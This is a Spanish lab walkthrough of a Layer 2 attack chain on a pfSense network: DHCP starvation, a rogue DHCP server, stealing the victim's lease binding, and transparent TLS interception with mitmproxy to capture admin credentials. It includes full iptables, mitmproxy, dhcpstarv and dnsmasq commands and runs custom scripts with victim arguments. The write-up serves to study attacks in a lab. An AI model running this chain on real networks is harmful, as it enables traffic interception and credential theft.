# Parte 3 — DHCP Starvation + Rogue DHCP sin ARP (pfSense)

> Tercera cadena del laboratorio de ataques de Capa 2. Es una **alternativa sin ARP** a la Chain 1: llega al mismo objetivo (posicionamiento MITM contra el panel de pfSense y captura de credenciales/sesión del admin), pero el posicionamiento se logra por **DHCP** en vez de envenenar ARP. El foothold de partida es el mismo: Empleado 1 con privilegios de root.

![Kill chain 3 — visión general](images/c3-00-overview.png)

## Verificación previa al ataque

![Leases antes del ataque](images/c3-01-leases-antes.png)

Dentro del firewall podemos ver que en los leases de DHCP aparece la `.104`, que es justamente la máquina que queremos atacar (`adminvictima`).

## 1. Descubrimiento

Comenzamos parados en Empleado 1 con privilegios de root, tras un foothold mediante algún método de acceso inicial.

![Descubrimiento de la víctima](images/c3-02-descubrimiento.png)

Descubrimos la MAC e IP interna de nuestra LAN del nuevo integrante, `adminvictima`:

```
10.0.10.104
bc:24:11:dd:9f:89
```

## 2. Preparamos la máquina de ataque (Empleado 1)

**1. Forwarding**

```
sysctl -w net.ipv4.ip_forward=1
```

Habilita el forwarding de paquetes; de otro modo el kernel descartaría cualquier paquete que no sea para nuestra interfaz.

**2. Reglas de iptables**

```
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
```

Reescribe la IP de origen de los paquetes que reenviamos, para que la respuesta del gateway real vuelva por nosotros.

```
iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080
```

Redirige todo el tráfico del puerto 443 hacia el 8080, donde más adelante tendremos el proxy MITM escuchando.

**3. Levantamos el proxy**

```
mitmproxy --mode transparent --showhost --ssl-insecure -p 8080
```

Inicia mitmproxy en modo transparente, escuchando en el 8080 y con su propio certificado HTTPS.

![mitmproxy listo](images/c3-03-mitmproxy-listo.png)

## 3. Cadena de ataque

**T1. Starver**

```
python3 starver.py
```

El `starver` analiza el pool de IPs del servidor DHCP y lo agota, anclando todas las IPs disponibles a MACs spoofeadas. Lanzamos y esperamos a que agote el pool.

![Starver — pool agotado](images/c3-04-starver-pool.png)

Queda al 99% porque faltan unas pocas IPs; luego las va renovando con el tiempo para mantener el pool ocupado.

**T2. Vigil**

```
python3 vigil.py
```

En paralelo lanzamos el `vigil`, que observa los DISCOVER de la víctima y confirma si el servidor real todavía le ofrece IP.

![Vigil — configuración](images/c3-05-vigil-config.png)

---

![Vigil — salida](images/c3-06-vigil-salida.png)

**T3. Rogue**

```
python3 rogue.py
```

Lanzamos el rogue una vez agotado el pool del DHCP legítimo. Este script levanta nuestro propio servidor DHCP, escuchando en el segmento, que responde a los dispositivos que piden configuración — mintiendo en el gateway (nosotros) y el DNS.

![Rogue — oferta a la víctima](images/c3-07-rogue-oferta.png)

Podemos ver que ofreció la `.64` hacia la MAC de `adminvictima`.

**T4. Thief**

```
python3 thief.py
```

El `thief` hace dos cosas: manda un **release** spoofeando a la víctima hacia el servidor DHCP legítimo (pfSense elimina su lease de la tabla) y, acto seguido, **reclama esa misma IP con una MAC falsa**. Así, cuando la víctima intente renovar su IP, pfSense se la NAKea (ya pertenece a otra MAC) y la fuerza a hacer un DISCOVER nuevo que, con el pool agotado, solo contesta nuestro rogue.

Esto es necesario porque, si no, pfSense **reserva** esa IP para la MAC de la víctima, lo que impide que el pool se agote al 100% solo con el `starver.py`.

![Thief — robo del binding](images/c3-08-thief.png)

> **Resumen de la cadena:** starvation agota el pool → vigil observa → rogue escucha → thief libera la IP real de la víctima y se la roba con una MAC falsa, para que pfSense le mande NAK y la víctima caiga al rogue.

**Observación clave:** el starvation + rogue clásico **no** desaloja a un cliente ya conectado — la víctima renueva su lease por unicast, invisible en un bridge switcheado, y conserva su IP real. La solución limpia (y sin ARP) es robar el binding de la IP para que el propio pfSense emita el NAK; es más sigiloso que un MAC flooding.

### Fin

Una vez que la víctima tiene nuestro rogue como gateway, ya estamos posicionados como MITM. Junto con las reglas de iptables, reenviamos su tráfico de internet hacia el gateway real como si fuera nuestro. La víctima se queda únicamente con nosotros como gateway y no busca otro.

> **A tener en cuenta:** no levantamos resolver DNS, así que si la víctima consulta por dominios, esas conexiones fallan. Para esta cadena no importa, porque el posicionamiento por gateway intercepta por IP.

## 4. Confirmar intercepción y posicionamiento desde la víctima

**1. Verificar posicionamiento**

```
ip route show
```

Nos muestra el gateway actual.

![Verificación del gateway en la víctima](images/c3-09-gateway-victima.png)

Vemos que ahora el gateway es la IP de Empleado 1, `10.0.10.103`.

**2. Verificar intercepción**

```
printf 'GET / HTTP/1.1\r\nHost: 10.0.30.1\r\nConnection: close\r\n\r\n' | openssl s_client -connect 10.0.30.1:443 -quiet 2>/dev/null
```

Consultamos al panel de pfSense (en otro segmento, `10.0.30.1`) para ver si la petición pasa por el proxy de Empleado 1.

![Test con openssl](images/c3-10-openssl-test.png)

Al ejecutar el comando anterior en la máquina víctima, volvemos a Empleado 1 y, dentro de la shell de mitmproxy, vemos la intercepción y el descifrado del tráfico HTTPS.

![Flujo en mitmproxy](images/c3-11-mitmproxy-flujo.png)

![Flujo en mitmproxy (detalle)](images/c3-12-mitmproxy-flujo-2.png)

> **Nota sobre el posicionamiento por gateway:** el MITM por gateway solo captura tráfico hacia destinos **no locales**. Funciona contra el panel en `10.0.30.1` (otro segmento), pero no capturaría un acceso a una IP de la misma subred.

## 5. Camino paralelo con herramientas conocidas

Usando herramientas que ya usa la comunidad podemos llegar prácticamente al mismo resultado, incluso más fácil. La explicación larga y cada script por separado ayuda a comprender mejor el ataque; esta sección muestra el equivalente off-the-shelf.

La misma cadena se puede reproducir reemplazando cada script propio por su equivalente. La única pieza sin reemplazo limpio es el `thief`, que se mantiene.

**T1. Starvation — `dhcpstarv`** (reemplaza a `starver.py`)

```
dhcpstarv -i eth0
```

`dhcpstarv` pide los leases completando el handshake DORA y los renueva periódicamente, agotando el pool igual que nuestro script.

> **Nota:** probamos primero `yersinia dhcp -attack 1 -i eth0`, pero yersinia **solo floodea DISCOVER sin completar el REQUEST**, por lo que pfSense ofrece IPs pero no las commitea → el pool nunca se agota. Contra pfSense (ISC/Kea) hay que usar una herramienta que complete el REQUEST, como `dhcpstarv` o nuestro `starver.py`.

**T2. Rogue — `dnsmasq`** (reemplaza a `rogue.py`)

```
sysctl -w net.ipv4.ip_forward=1
iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE
dnsmasq -d --port=0 -i eth0 --dhcp-range=10.0.10.50,10.0.10.90,120 --dhcp-option=3,10.0.10.103 --dhcp-option=6,10.0.10.103 --dhcp-authoritative
```

Levanta `dnsmasq` como servidor DHCP falso. `--dhcp-option=3` entrega el gateway falso (Empleado 1, `.103`) y `--dhcp-option=6` el DNS. `--port=0` apaga el servicio DNS de dnsmasq para que no choque con el puerto 53 (si no, falla con _Address already in use_). `--dhcp-authoritative` lo hace responder de forma autoritativa y NAKear leases que no conoce.

**T3. Thief** (se mantiene — sin equivalente off-the-shelf)

```
python3 thief.py -i eth0 -s 10.0.10.1 --victim-ip 10.0.10.104 --victim-mac bc:24:11:dd:9f:89
```

El forzado de un cliente ya conectado no tiene herramienta estándar que lo haga quirúrgicamente. Lo más parecido es `dhcpig`, que libera los leases de los vecinos, pero reintroduce ARP (manda ARP gratuito y escanea la LAN) y es mucho más ruidoso y bruto. `yersinia` solo tiene un release crudo. Nuestro `thief.py` libera la IP de la víctima para que `dhcpstarv` la tome al instante y pfSense termine NAKeándola — más limpio, sigiloso y 100% sin ARP.

**T4. Intercepción — `mitmproxy`**

```
iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080
mitmproxy --mode transparent --showhost --ssl-insecure -p 8080
```

Esta pieza ya era estándar desde la cadena principal, no cambia.

> **Observación sobre bettercap:** no cubre esta cadena. Su posicionamiento MITM es por **ARP** (`arp.spoof`); no tiene módulo nativo de DHCP starvation ni rogue DHCP — serviría para la Chain 1 (ARP), no para esta vía DHCP.

---

*Chain 3 completa, 100% sin ARP: DHCP starvation → rogue DHCP → gateway envenenado → intercepción TLS. El forzado de un cliente ya conectado sin ARP (robo del binding de la IP) es el punto donde la técnica propia aporta algo que las herramientas off-the-shelf no tienen.*
